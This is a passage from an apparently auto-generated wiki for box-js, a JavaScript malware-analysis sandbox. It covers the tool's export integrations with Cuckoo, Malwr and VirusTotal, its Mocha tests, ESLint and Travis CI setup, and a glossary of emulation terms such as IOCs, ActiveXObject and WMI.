Sources: [integrations/export/export.js:90-145]()

---

## Third-Party Integration Handlers

The export script branches depending on which flags are supplied from `flags.json` [integrations/export/export.js:168-197](). 

### 1. Cuckoo Sandbox Integration
*   Triggered by flags like `--cuckoo-urls`, `--cuckoo-all-files`, or `--cuckoo-executables` [integrations/export/export.js:169]().
*   Requires a valid `--cuckoo-address` [integrations/export/export.js:170-172]().
*   Submits URLs or binary resources to the Cuckoo REST API endpoints.

### 2. Malwr Integration
*   Triggered by `--malwr-all-files` or `--malwr-executables` [integrations/export/export.js:181]().
*   Requires a valid `--malwr-key` API key [integrations/export/export.js:182-184]().
*   Instantiates a `RateLimiter` set to 1 request per second to remain polite to the service [integrations/export/export.js:179-185]().

### 3. VirusTotal Integration
*   Triggered by `--vt-urls`, `--vt-all-files`, or `--vt-executables` [integrations/export/export.js:190]().
*   Requires `--vt-key` [integrations/export/export.js:191-193]().
*   Enforces public or private API limits (defaulting to 4 requests per minute via `RateLimiter`) [integrations/export/export.js:194-196]().

Sources: [integrations/export/export.js:168-197](), [flags.json:1-342]()

---
Sources: [integrations/export/export.js:1-318](), [flags.json:1-342]()

---

# Page: Testing, Linting and CI

# Testing, Linting and CI

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.eslintignore](.eslintignore)
- [.eslintrc.js](.eslintrc.js)
- [.gitmodules](.gitmodules)
- [.travis.yml](.travis.yml)
- [RELEASE_NOTES.txt](RELEASE_NOTES.txt)
- [test/test.js](test/test.js)

</details>



## Purpose and Scope
This page details the quality assurance, testing infrastructure, code style linting, and continuous integration (CI) pipelines used in `box-js`. It covers the Mocha test suite (`test/test.js`), the ESLint configuration and ignore rules (`.eslintrc.js`, `.eslintignore`), the Travis CI build pipeline (`.travis.yml`), version tracking via release notes (`RELEASE_NOTES.txt`), and repository structure management (`.gitmodules`).

---

## 1. Test Suite Architecture (`test/test.js`)
The automated test suite uses Mocha (`/* eslint-env mocha */`) to validate core system behaviors, CLI operations, and package configurations [test/test.js:1-42](). Tests interact directly with the command-line entry point (`run.js`) using Node's `child_process.exec` and temporary files initialized via `os.tmpdir()` [test/test.js:3-8]().

### Key Test Blocks
- **`package.json` Validation**: Asserts that the project manifest exists, is parseable JSON, and defines a valid executable mapping for `box-js` under the `bin` property [test/test.js:10-18]().
- **`run.js` CLI Tests**: 
  - Verifies that `run.js` is accessible on the filesystem [test/test.js:20-25]().
  - Ensures the CLI displays usage instructions when invoked without arguments (`node run.js`) [test/test.js:26-32]().
  - Tests successful execution against a blank temporary script (`tmpDir/blank.js`) [test/test.js:33-37]().
  - Contains placeholder blocks for folder-level scanning and multiple path arguments [test/test.js:38-39]().
- **`analyze.js` Stub**: Provides an empty suite structure reserved for sandbox preprocessing and execution tests [test/test.js:42-43]().

```mermaid
graph TD
    "MochaTestSuite"["test/test.js"] -->|"Executes package check"| "PackageJson"["package.json"]
    "MochaTestSuite"["test/test.js"] -->|"Spawns CLI"| "RunJs"["run.js"]
    "RunJs"["run.js"] -->|"Reads temporary file"| "TmpScript"["os.tmpdir()/blank.js"]
    "MochaTestSuite"["test/test.js"] -->|"Reserves tests"| "AnalyzeJs"["analyze.js"]

    subgraph "Code Entity Space"
    PackageJson
    RunJs
    TmpScript
    AnalyzeJs
    end
```
*Figure 1: Test execution topology linking Mocha test suites to filesystem targets and CLI entry points.*

Sources: `test/test.js`

---

## 2. Linting and Code Style (`.eslintrc.js` & `.eslintignore`)
Code style and syntactic consistency are enforced using ESLint, configured via `.eslintrc.js` [.eslintrc.js:1-30]() and restricted by `.eslintignore` [.eslintignore:1-3]().

### ESLint Configuration (`.eslintrc.js`)
- **Parser**: Uses `babel-eslint` to support modern ECMAScript features [.eslintrc.js:2]().
- **Extends**: Inherits rules from the `google` style guide [.eslintrc.js:3]().
- **Environment**: Targets the `node` environment [.eslintrc.js:4-6]().
- **Custom Rule Overrides**:
  - `indent`: Enforces tab-based indentation with switch-case depth 1 (`[2, "tab", {SwitchCase: 1}]`) [.eslintrc.js:15]().
  - `quotes`: Requires double quotes for strings (`["error", "double"]`) [.eslintrc.js:28]().
  - `camelcase`: Allows property names without camelcase enforcement (`[1, {properties: "never"}]`) [.eslintrc.js:9-11]().
  - Disabled or relaxed rules include `max-len`, `require-jsdoc`, `no-extend-native`, and `no-loop-func` [.eslintrc.js:16,19,22,29]().

### Ignored Paths (`.eslintignore`)
The linter skips analysis on generated artifacts, test samples, and core runtime patches [.eslintignore:1-3]():
- `samples/` [.eslintignore:1]()
- `*.results` [.eslintignore:2]()
- `patch.js` [.eslintignore:3]()

```mermaid
graph TD
    "ESLintRunner"["ESLint Engine"] -->|"Parses code using"| "BabelParser"["babel-eslint"]
    "ESLintRunner"["ESLint Engine"] -->|"Inherits rules from"| "GoogleStyle"["google"]
    "ESLintRunner"["ESLint Engine"] -->|"Applies overrides"| "CustomRules"[".eslintrc.js rules"]
    "ESLintRunner"["ESLint Engine"] -->|"Excludes paths"| "IgnoreList"["samples/ and *.results"]

    subgraph "Code Entity Space"
    BabelParser
    GoogleStyle
    CustomRules
    IgnoreList
    end
```
*Figure 2: Linting architecture showing configuration dependencies and exclusion boundaries.*

Sources: `.eslintrc.js`, `.eslintignore`

---

## 3. Continuous Integration (`.travis.yml`)
Automated regression testing is executed via Travis CI [.travis.yml:1-6](). 

### Configuration Details
- **Language Environment**: Configured for Node.js (`language: node_js`) [.travis.yml:1]().
- **Node Versions**: Tests against multiple runtime versions [.travis.yml:2-4]():
  - `'6'`: The first supported Node version implementing required ES6 features [.travis.yml:3]().
  - `'node'`: The latest stable release [.travis.yml:4]().
- **Test Command**: Executes `npm run test` upon build initialization [.travis.yml:5-6]().

Sources: `.travis.yml`

---

## 4. Release Notes and Version Workflow (`RELEASE_NOTES.txt`)
Project versions, feature additions, and bug fixes are maintained chronologically in `RELEASE_NOTES.txt` [RELEASE_NOTES.txt:1-88](). Each release block records updates to sandboxing capabilities (such as `vm2` fixes, clipboard tracking, localStorage URL logging, WMI additions, CLI flags like `--fake-reg-read` and `--check`), parser upgrades (Acorn), and emulation logic [RELEASE_NOTES.txt:1-87](). This document serves as the historical release changelog for the repository.

Sources: `RELEASE_NOTES.txt`

---

## 5. Repository Modules (`.gitmodules`)
Submodule management is initialized via `.gitmodules` [.gitmodules:1](). The file acts as a placeholder for tracking external dependencies or integrated repositories.

Sources: `.gitmodules`

---

# Page: Glossary

# Glossary

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [analyze.js](analyze.js)
- [emulator/WMI.js](emulator/WMI.js)
- [flags.json](flags.json)
- [lib.js](lib.js)

</details>



## Purpose and Scope

This page provides precise technical definitions for key terms, data structures, flags, and architectural components used across the `box-js` codebase. Each entry details the core definition, its role in the emulation pipeline, and explicit code pointers to its implementation or configuration.

---

## Core Emulation and System Terms

### IOC (Indicators of Compromise)
Behaviors identified during sample execution that indicate malicious activity, such as unauthorized registry modifications, file creation, or command shell execution. IOCs are collected in-memory and serialized to disk.
* **Implementation:** `lib.js:99-103` [lib.js:99-103]()
* **Output Artifact:** `IOC.json` (`README.md:41` [README.md:41]())

### CLSID (Class Identifier)
A globally unique identifier (GUID) used in the Windows Component Object Model (COM) to register and instantiate ActiveX objects (e.g., `Scripting.FileSystemObject`). `box-js` maps these identifiers or component names to emulated JavaScript prototypes.
* **Implementation:** Instantiated via the ActiveX proxy factory in `analyze.js` [analyze.js:1-15]().

### ActiveXObject
The global constructor intercepted by `box-js` to emulate Windows COM object instantiation. When a sample invokes `new ActiveXObject("...")`, the engine routes the call to the corresponding stubbed module inside the `emulator/` directory.
* **Implementation:** `analyze.js` [analyze.js:1-15](); Emulator modules (`emulator/WScriptShell.js`, `emulator/WMI.js`).

### WSH (Windows Script Host)
The emulated scripting environment providing core execution objects such as `WScript`, `WScript.Shell`, and `WScript.Network`. It exposes host properties like `WScript.FullName`, `WScript.ScriptFullName`, and methods like `WScript.Sleep()`.
* **Implementation:** `emulator/WScriptShell.js`, `patch.js` [patch.js:1-50]().

### WMI / WQL (Windows Management Instrumentation / WQL Query Language)
The system reconnaissance layer emulated by `box-js`. It processes WQL queries (e.g., `SELECT * FROM Win32_Process`) against mock database tables containing standard system configurations.
* **Implementation:** `emulator/WMI.js:11-168` [emulator/WMI.js:11-168]().

### EventTable
Internal data structures and lookup tables within the WMI subsystem that manage mock system events, processes, and service states queried by scripts during host profiling.
* **Implementation:** `emulator/WMI.js:9-168` [emulator/WMI.js:9-168]().

```mermaid
graph TD
    subcode["Natural Language Space"]
    code["Code Entity Space"]

    subcode -->|"ActiveX / COM Instantiation"| code
    subcode -->|"System Reconnaissance"| code
    subcode -->|"Behavior Tracking"| code

    subcode_activex["ActiveXObject / CLSID"] --> code_activex["analyze.js (Component Factory)"]
    subcode_wmi["WMI / WQL / EventTable"] --> code_wmi["emulator/WMI.js (Tables & Queries)"]
    subcode_ioc["IOC Generation"] --> code_ioc["lib.js (logIOC)"]

    style subcode fill:none,stroke:#000,stroke-width:1px
    style code fill:none,stroke:#000,stroke-width:1px
```
*Sources: `analyze.js`, `emulator/WMI.js`, `lib.js`*

---

## Rewriting and Pipeline Terms

### Rewrite Passes
Abstract Syntax Tree (AST) transformations applied to the input sample prior to VM execution. These passes normalize obfuscated control flow, catch blocks, equality comparisons, and prototype assignments.
* **Implementation:** `analyze.js:2-3` [analyze.js:2-3](); `loop_rewriter.js`, `equality_rewriter.js`.

### cc_on
Conditional compilation (`/*@cc_on ... @*/`) directives used in JScript to execute environment-specific code. `box-js` includes dedicated rewrite passes to strip or evaluate conditional compilation tags.
* **Implementation:** `flags.json:126-129` [flags.json:126-129](); `analyze.js`.

### Dangerous VM
The underlying JavaScript execution sandbox. `box-js` leverages environments like `vm2` to execute untrusted, potentially malicious sample code while constraining access to the host Node.js runtime.
* **Implementation:** `analyze.js:9` [analyze.js:9]().

### HTA (HTML Application)
Windows application format containing embedded HTML, CSS, and JScript/VBScript. `box-js` analyzes HTA files by prepending browser and DOM stubs.
* **Implementation:** `README.md:50-54` [README.md:50-54](); `analyze.js:12-14` [analyze.js:12-14]().

### Boilerplate
Pre-defined browser and DOM stub environments (`boilerplate.js`) that supply missing objects (such as `document`, `window`, and `navigator`) required by HTA and browser-targeted scripts.
* **Implementation:** `README.md:50-54` [README.md:50-54]().

### Prepended Code
Code injected into the execution pipeline immediately before the sample runs, configured via the `--prepended-code` command-line argument. This allows custom stubs or overrides to be loaded dynamically.
* **Implementation:** `README.md:94-98` [README.md:94-98](); `flags.json:66-69` [flags.json:66-69]().

```mermaid
graph TD
    subcode["Pipeline & Rewriting Concepts"]
    code["AST & Execution Modules"]

    subcode -->|"AST Normalization"| code
    subcode -->|"Conditional Compilation"| code
    subcode -->|"Stub Injection"| code

    subcode_passes["Rewrite Passes"] --> code_passes["loop_rewriter.js & equality_rewriter.js"]
    subcode_ccon["cc_on Directive"] --> code_ccon["flags.json & analyze.js"]
    subcode_boilerplate["Boilerplate / Prepended Code"] --> code_boilerplate["README.md & analyze.js"]

    style subcode fill:none,stroke:#000,stroke-width:1px
    style code fill:none,stroke:#000,stroke-width:1px
```
*Sources: `analyze.js`, `loop_rewriter.js`, `equality_rewriter.js`, `flags.json`, `README.md`*

---

## Runtime Behavior and Instrumentation Terms

### proxify / noCasePropObj
An ES6 Proxy-based utility that wraps objects to make property lookups case-insensitive. Since Windows COM and WMI objects are case-insensitive, `noCasePropObj` intercepts `get`, `set`, and `deleteProperty` traps to normalize property keys to uppercase.
* **Implementation:** `lib.js:150-227` [lib.js:150-227]().

### Throttling
Rate-limiting mechanisms designed to prevent console flooding and infinite execution loops during file writes, command execution, or large resource dumps.
* **Implementation:** `lib.js:124-148` [lib.js:124-148]().

### Fake-Download
A configuration flag (`--fake-download`) that instructs network stubs to simulate successful HTTP downloads and return stubbed payloads instead of failing or contacting live infrastructure.
* **Implementation:** `flags.json:96-99` [flags.json:96-99](); `README.md:31` [README.md:31]().

---

## Artifacts and Output Terms

### Snippets
Dynamic code segments, executed shell commands, or evaluated script chunks captured during analysis and serialized to disk.
* **Implementation:** `lib.js:52-56` [lib.js:52-56]().
* **Output Artifact:** `snippets.json` (`README.md:37` [README.md:37]()).

### Resources
Files, ADODB streams, and payloads written to disk by the emulated script during analysis, recorded alongside their cryptographic hashes and file types.
* **Implementation:** `lib.js:15` [lib.js:15](); `lib.js:128-131` [lib.js:128-131]().
* **Output Artifact:** `resources.json` (`README.md:40` [README.md:40]()).

### Active URLs
URLs identified during analysis that exhibit high-confidence indicators of malware distribution or payload staging.
* **Implementation:** `lib.js:13` [lib.js:13](); `lib.js:105-110` [lib.js:105-110]().
* **Output Artifact:** `active_urls.json` (`README.md:39` [README.md:39]()).

---
Sources: `lib.js`, `flags.json`, `README.md`, `analyze.js`, `emulator/WMI.js`, `loop_rewriter.js`, `equality_rewriter.js`